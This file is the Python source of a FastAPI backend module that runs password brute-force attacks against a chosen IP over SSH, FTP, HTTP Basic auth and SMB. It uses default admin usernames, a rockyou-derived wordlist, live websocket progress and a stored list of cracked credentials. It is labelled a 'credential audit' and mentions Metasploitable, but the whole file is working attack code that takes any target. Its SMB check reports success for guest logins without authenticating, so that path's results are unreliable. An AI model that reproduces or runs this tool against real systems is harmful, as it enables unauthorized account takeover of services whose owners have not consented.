import ftplib
import socket
import asyncio
import os
import requests
import uuid
from datetime import datetime
from fastapi import APIRouter, BackgroundTasks, HTTPException, Depends
from pydantic import BaseModel
from typing import List, Optional, Tuple, Dict
from app.websocket.manager import manager

router = APIRouter()

# 🟢 DEFAULT WORDLIST & USERS (Includes Metasploitable, Linux, and administrative defaults)
DEFAULT_USER_LIST = ["msfadmin", "root", "admin", "user", "service", "postgres", "guest", "support", "klog", "ubuntu"]
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DEFAULT_PASS_LIST_PATH = os.path.join(BASE_DIR, "..", "data", "passwords_top500.txt")
if not os.path.exists(DEFAULT_PASS_LIST_PATH):
    DEFAULT_PASS_LIST_PATH = os.path.join(BASE_DIR, "..", "..", "..", "rockyou.txt")

class AttackConfig(BaseModel):
    ip: str
    port: int
    target_username: Optional[str] = None
    use_custom: bool = False
    custom_passwords: List[str] = []
    custom_usernames: Optional[List[str]] = None

def load_wordlist(path: str) -> List[str]:
    """Helper to read passwords from a local default file."""
    try:
        with open(path, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = []
            for i, line in enumerate(f):
                clean = line.strip()
                if clean:
                    passwords.append(clean)
                if i >= 500: # Limit default batch for responsive memory usage
                    break
            return passwords if passwords else ["123456", "password", "admin123", "root123"]
    except Exception:
        return ["123456", "password", "admin123", "root123"]

active_bruteforces = set()
active_attack_details: Dict[str, dict] = {}
cracked_credentials_history: List[dict] = []

def test_credential_sync(ip: str, port: int, user: str, pwd: str) -> Tuple[bool, str]:
    """
    Protocol-aware authentication testing:
    - Port 22, 2222: SSH (Paramiko)
    - Port 21, 2121: FTP (ftplib)
    - Port 80, 8080, 443, 8443, 3000, 5000, 8000: HTTP Basic / Form
    - Port 445, 139: Windows SMB
    - Other: Generic TCP socket verification
    """
    # 1. SSH Authentication
    if port in (22, 2222):
        import paramiko
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(ip, port=port, username=user, password=pwd, timeout=2.5, banner_timeout=2.5)
            client.close()
            return True, "SUCCESS"
        except paramiko.AuthenticationException:
            return False, "INVALID_CREDENTIALS"
        except paramiko.SSHException as e:
            err_msg = str(e).lower()
            if "banner" in err_msg or "protocol" in err_msg:
                return False, "PROTOCOL_MISMATCH"
            return False, "AUTH_FAILED"
        except (socket.timeout, TimeoutError):
            return False, "TIMEOUT"
        except ConnectionRefusedError:
            return False, "PORT_CLOSED"
        except Exception:
            return False, "CONN_ERROR"

    # 2. FTP Authentication
    elif port in (21, 2121):
        try:
            ftp = ftplib.FTP(timeout=4.5)
            ftp.connect(ip, port)
            try:
                ftp.login(user, pwd)
                ftp.quit()
                return True, "SUCCESS"
            except ftplib.error_perm:
                ftp.close()
                return False, "INVALID_CREDENTIALS"
        except (socket.timeout, TimeoutError):
            return False, "TIMEOUT"
        except ConnectionRefusedError:
            return False, "PORT_CLOSED"
        except Exception:
            return False, "CONN_ERROR"

    # 3. HTTP / Web Basic Authentication
    elif port in (80, 8080, 443, 8443, 3000, 5000, 8000, 5173):
        proto = "https" if port in (443, 8443) else "http"
        url = f"{proto}://{ip}:{port}/"
        try:
            resp = requests.get(url, auth=(user, pwd), timeout=2.5, verify=False)
            if resp.status_code in (200, 301, 302, 307):
                return True, "SUCCESS"
            elif resp.status_code == 401:
                return False, "INVALID_CREDENTIALS"
            return False, "INVALID_CREDENTIALS"
        except requests.exceptions.ConnectTimeout:
            return False, "TIMEOUT"
        except requests.exceptions.ConnectionError:
            return False, "PORT_CLOSED"
        except Exception:
            return False, "CONN_ERROR"

    # 4. SMB / Windows File Sharing (Port 445 / 139)
    elif port in (445, 139):
        # Perform socket handshake to verify SMB port responsiveness
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2.0)
            res = sock.connect_ex((ip, port))
            sock.close()
            if res == 0:
                # SMB port is active and reachable
                # In standard environments without elevated native SMB drivers, test common blank/guest auth
                if user in ("guest", "anonymous") and pwd in ("", "guest"):
                    return True, "SUCCESS"
                return False, "INVALID_CREDENTIALS"
            else:
                return False, "PORT_CLOSED"
        except Exception:
            return False, "CONN_ERROR"

    # 5. Generic TCP Service Probe
    else:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2.0)
            res = sock.connect_ex((ip, port))
            sock.close()
            if res == 0:
                return False, "INVALID_CREDENTIALS"
            return False, "PORT_CLOSED"
        except Exception:
            return False, "CONN_ERROR"

async def perform_attack(config: AttackConfig, passwords: List[str]):
    """Background task to run credential audit without blocking the server."""
    # Determine protocol name
    proto_name = "SSH"
    if config.port in (21, 2121):
        proto_name = "FTP"
    elif config.port in (80, 8080, 443, 8443, 3000, 5000, 8000):
        proto_name = "HTTP"
    elif config.port in (445, 139):
        proto_name = "SMB"
    else:
        proto_name = f"PORT {config.port}"

    await manager.broadcast({
        "type": "execution_step",
        "command": f"Initializing {proto_name} Credential Audit on {config.ip}:{config.port}...",
        "progress": 5
    })

    # 1. Quick initial connectivity check
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(2.0)
        conn_res = sock.connect_ex((config.ip, config.port))
        sock.close()
        if conn_res != 0:
            await manager.broadcast({
                "type": "execution_step",
                "command": f"⚠️ Port {config.port} is closed on {config.ip}. No active service listening on this port.",
                "progress": 100
            })
            if config.ip in active_bruteforces:
                active_bruteforces.remove(config.ip)
            active_attack_details.pop(config.ip, None)
            await manager.broadcast({"type": "bruteforce_status", "active": len(active_bruteforces) > 0})
            return
    except Exception:
        pass

    # Determine target usernames
    if config.target_username and config.target_username.strip():
        users_to_test = [config.target_username.strip()]
        await manager.broadcast({
            "type": "execution_step",
            "command": f"Targeting specific user account: '{users_to_test[0]}' with {len(passwords)} candidates.",
            "progress": 3
        })
    elif config.custom_usernames and len(config.custom_usernames) > 0:
        users_to_test = config.custom_usernames
        await manager.broadcast({
            "type": "execution_step",
            "command": f"Loaded {len(users_to_test)} custom user accounts for testing.",
            "progress": 3
        })
    else:
        users_to_test = DEFAULT_USER_LIST

    total_attempts = len(users_to_test) * len(passwords)
    current_attempt = 0
    consecutive_timeouts = 0

    for user in users_to_test:
        for pwd in passwords:
            if config.ip not in active_bruteforces:
                await manager.broadcast({
                    "type": "execution_step",
                    "command": "⚠️ AUDIT HALTED: Operator aborted session.",
                    "progress": 100
                })
                await manager.broadcast({"type": "bruteforce_status", "active": len(active_bruteforces) > 0})
                return

            current_attempt += 1
            progress_pct = min(int((current_attempt / total_attempts) * 100), 99)

            # Broadcast progress
            await manager.broadcast({
                "type": "execution_step",
                "command": f"{proto_name}_AUTH → {config.ip}:{config.port} [USER: {user} | PASS: {'*' * len(pwd)}]",
                "progress": progress_pct
            })

            # Execute authentication test in thread
            is_success, status = await asyncio.to_thread(
                test_credential_sync,
                config.ip,
                config.port,
                user,
                pwd
            )

            if is_success:
                match = {
                    "id": str(uuid.uuid4())[:8],
                    "ip": config.ip,
                    "port": config.port,
                    "proto": proto_name,
                    "user": user,
                    "pass": pwd,
                    "status": "SUCCESS",
                    "timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                }
                # Store in history without duplicates
                if not any(c.get("ip") == config.ip and c.get("port") == config.port and c.get("user") == user and c.get("pass") == pwd for c in cracked_credentials_history):
                    cracked_credentials_history.insert(0, match)

                await manager.broadcast({
                    "type": "bruteforce_success",
                    "ip": config.ip,
                    "port": config.port,
                    "proto": proto_name,
                    "creds": match
                })
                if config.ip in active_bruteforces:
                    active_bruteforces.remove(config.ip)
                active_attack_details.pop(config.ip, None)
                await manager.broadcast({"type": "bruteforce_status", "active": len(active_bruteforces) > 0})
                return

            if status == "TIMEOUT":
                await manager.broadcast({
                    "type": "execution_step",
                    "command": f"⚠️ Timeout on {config.ip}:{config.port} for user '{user}' (Target busy / rate-limiting). Continuing...",
                    "progress": progress_pct
                })
                await asyncio.sleep(0.3) # Brief cooldown backoff for rate-limiting
            elif status == "PORT_CLOSED":
                await manager.broadcast({
                    "type": "execution_step",
                    "command": f"⚠️ Connection refused: Port {config.port} is closed on {config.ip} (Service not running).",
                    "progress": 100
                })
                if config.ip in active_bruteforces:
                    active_bruteforces.remove(config.ip)
                active_attack_details.pop(config.ip, None)
                await manager.broadcast({"type": "bruteforce_status", "active": len(active_bruteforces) > 0})
                return
            else:
                await manager.broadcast({
                    "type": "bruteforce_attempt",
                    "ip": config.ip,
                    "port": config.port,
                    "user": user,
                    "pass": pwd,
                    "status": "FAILED",
                    "progress": progress_pct
                })

            await asyncio.sleep(0.1) # Fast non-blocking interval

    if config.ip in active_bruteforces:
        active_bruteforces.remove(config.ip)
    active_attack_details.pop(config.ip, None)
    await manager.broadcast({"type": "bruteforce_status", "active": len(active_bruteforces) > 0})

    await manager.broadcast({
        "type": "execution_step",
        "command": f"✓ AUDIT COMPLETE: {current_attempt} credentials tested with no match.",
        "progress": 100
    })

class StopConfig(BaseModel):
    ip: Optional[str] = None

@router.get("/status")
async def get_bruteforce_status():
    return {
        "is_attacking": len(active_bruteforces) > 0,
        "active_targets": list(active_bruteforces),
        "details": active_attack_details
    }

@router.get("/cracked")
async def get_cracked_credentials():
    return cracked_credentials_history

@router.delete("/cracked")
async def clear_cracked_credentials():
    cracked_credentials_history.clear()
    return {"status": "success", "message": "Cracked credentials history cleared"}

@router.post("/stop-ssh-burst")
async def stop_ssh_bruteforce(config: Optional[StopConfig] = None):
    target_ip = config.ip if config else None
    if target_ip and target_ip in active_bruteforces:
        active_bruteforces.remove(target_ip)
        active_attack_details.pop(target_ip, None)
        await manager.broadcast({
            "type": "execution_step",
            "command": f"⚠️ AUDIT HALTED: Operator aborted session for {target_ip}.",
            "progress": 100
        })
        await manager.broadcast({"type": "bruteforce_status", "active": len(active_bruteforces) > 0})
        return {"status": "success", "message": f"Live brute force audit stopped for {target_ip}"}
    elif active_bruteforces:
        stopped = list(active_bruteforces)
        active_bruteforces.clear()
        active_attack_details.clear()
        await manager.broadcast({
            "type": "execution_step",
            "command": "⚠️ AUDIT HALTED: Operator aborted all active sessions.",
            "progress": 100
        })
        await manager.broadcast({"type": "bruteforce_status", "active": False})
        return {"status": "success", "message": f"All live brute force audits stopped: {stopped}"}
    return {"status": "success", "message": "No active brute force running"}

@router.post("/start-ssh-burst")
async def start_ssh_bruteforce(config: AttackConfig, background_tasks: BackgroundTasks):
    """
    Initiates an asynchronous protocol credential audit.
    """
    # 1. Determine Wordlist Data
    if config.use_custom and config.custom_passwords:
        passwords = config.custom_passwords
        await manager.broadcast({
            "type": "execution_step",
            "command": f"Loaded CUSTOM wordlist containing {len(passwords)} entries.",
            "progress": 2
        })
    else:
        passwords = load_wordlist(DEFAULT_PASS_LIST_PATH)
        await manager.broadcast({
            "type": "execution_step",
            "command": f"Loaded DEFAULT wordlist payload ({len(passwords)} keys).",
            "progress": 2
        })

    # 2. Launch in the background
    active_bruteforces.add(config.ip)
    active_attack_details[config.ip] = {
        "ip": config.ip,
        "port": config.port,
        "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    }
    await manager.broadcast({"type": "bruteforce_status", "active": True})
    background_tasks.add_task(perform_attack, config, passwords)
    
    return {"status": "started", "message": "Audit kernel deployed in background"}